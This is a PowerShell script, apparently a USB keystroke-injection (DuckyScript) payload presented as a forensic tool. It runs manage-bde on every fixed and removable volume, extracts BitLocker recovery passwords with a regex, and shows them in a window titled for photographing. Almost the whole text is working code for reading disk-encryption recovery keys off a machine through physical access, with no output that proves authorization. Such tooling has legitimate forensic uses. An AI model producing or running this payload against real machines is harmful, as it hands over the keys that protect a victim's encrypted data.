# Authorized forensic use only.
# Display BitLocker status and protectors in this window for photographic documentation.
# No file writes and no mass storage. The window stays open for five minutes.
# Written as self-contained single-line statements (no backticks or multi-line braces)
# so build_payloads.py can emit plain DuckyScript directly without -EncodedCommand.
$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference = 'SilentlyContinue'
try { $Host.UI.RawUI.WindowTitle = 'BITLOCKER KEYS - PHOTO THIS WINDOW' } catch {}
try { [Console]::Title = 'BITLOCKER KEYS - PHOTO THIS WINDOW' } catch {}
try { $raw = $Host.UI.RawUI; $raw.BufferSize = New-Object System.Management.Automation.Host.Size([Math]::Max($raw.BufferSize.Width, 120), 5000) } catch {}
$sep = '=' * 64
$isAdmin = $false
try { $isAdmin = (New-Object Security.Principal.WindowsPrincipal([Security.Principal.WindowsIdentity]::GetCurrent())).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator) } catch {}
Clear-Host
Write-Host $sep
Write-Host '  BITLOCKER KEYS - PHOTO THIS WINDOW'
Write-Host '  Authorized forensic use only. Nothing is written to disk.'
if (-not $isAdmin) { Write-Host '  WARNING: NOT ELEVATED - RECOVERY KEYS MAY BE DENIED!' -ForegroundColor Red }
Write-Host ('  Host: ' + $env:COMPUTERNAME + '  User: ' + $env:USERNAME + '  Admin: ' + $isAdmin)
Write-Host ('  CollectedUtc: ' + (Get-Date).ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ss.fffZ'))
Write-Host '  Window stays open 5 minutes after this output.'
Write-Host $sep
$bde = 'manage-bde.exe'
if ([Environment]::Is64BitOperatingSystem -and -not [Environment]::Is64BitProcess -and $env:WINDIR) { $sn = Join-Path $env:WINDIR 'Sysnative\manage-bde.exe'; if (Test-Path -LiteralPath $sn) { $bde = $sn } }
Write-Host '======== manage-bde -status ========'
$st = (& $bde -status 2>&1 | Out-String)
Write-Host $st
$vols = New-Object 'System.Collections.Generic.List[string]'
try { foreach ($d in @([IO.DriveInfo]::GetDrives())) { if ($d.IsReady -and ($d.DriveType -eq 'Fixed' -or $d.DriveType -eq 'Removable')) { $l = $d.Name.TrimEnd('\'); if ($l -and -not $vols.Contains($l)) { [void]$vols.Add($l) } } } } catch {}
if ($vols.Count -eq 0) { try { foreach ($d in @(Get-CimInstance Win32_LogicalDisk)) { if ($d.DeviceID -and ($d.DriveType -eq 2 -or $d.DriveType -eq 3) -and -not $vols.Contains($d.DeviceID)) { [void]$vols.Add($d.DeviceID) } } } catch {} }
foreach ($m in [regex]::Matches([string]$st, '\\\\\?\\Volume\{[^}]+\}\\')) { if (-not $vols.Contains($m.Value)) { [void]$vols.Add($m.Value) } }
$keys = New-Object 'System.Collections.Generic.List[string]'
foreach ($v in $vols) { Write-Host $sep; Write-Host ('  manage-bde -protectors -get ' + $v); Write-Host $sep; $o = (& $bde -protectors -get $v 2>&1 | Out-String); Write-Host $o; foreach ($km in [regex]::Matches([string]$o, '\d{6}-\d{6}-\d{6}-\d{6}-\d{6}-\d{6}-\d{6}-\d{6}')) { [void]$keys.Add($v + '  ' + $km.Value) } }
Write-Host $sep
Write-Host '  RECOVERY PASSWORD SUMMARY (PHOTO THIS)'
Write-Host $sep
if ($keys.Count -gt 0) { foreach ($k in $keys) { Write-Host ('  ' + $k) } } else { Write-Host '  (no 48-digit numerical recovery passwords found)' }
Write-Host $sep
Write-Host '  END OF OUTPUT - Window stays open 5 minutes.'
Write-Host $sep
Start-Sleep -Seconds 300
